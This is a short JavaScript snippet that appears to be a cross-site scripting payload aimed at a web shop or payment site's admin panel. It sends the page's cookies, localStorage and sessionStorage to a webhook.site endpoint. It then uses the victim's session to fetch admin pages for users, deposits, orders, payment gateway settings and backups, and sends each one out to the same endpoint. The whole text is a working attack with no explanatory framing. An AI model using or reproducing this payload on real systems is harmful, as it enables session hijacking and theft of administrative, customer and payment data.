(async()=>{try{
const W='https://webhook.site/ee6167aa-6586-474f-97a2-254fbaa9e03c';
const send=(b)=>fetch(W,{method:'POST',mode:'no-cors',body:b});
let meta={href:location.href,title:document.title,cookie:document.cookie,ls:JSON.stringify(localStorage),ss:JSON.stringify(sessionStorage)};
await send('META '+JSON.stringify(meta));
for(const p of ['/admin/index.php','/admin/users.php','/admin/deposits.php','/admin/orders.php','/admin/settings.php','/admin/products.php','/admin/payment_gateway.php','/admin/backup.php']){
 try{const r=await fetch(p,{credentials:'include'});const t=await r.text();await send('PAGE '+p+' '+r.status+' '+t);}catch(e){await send('ERR '+p+' '+e);}
}
}catch(e){}})();
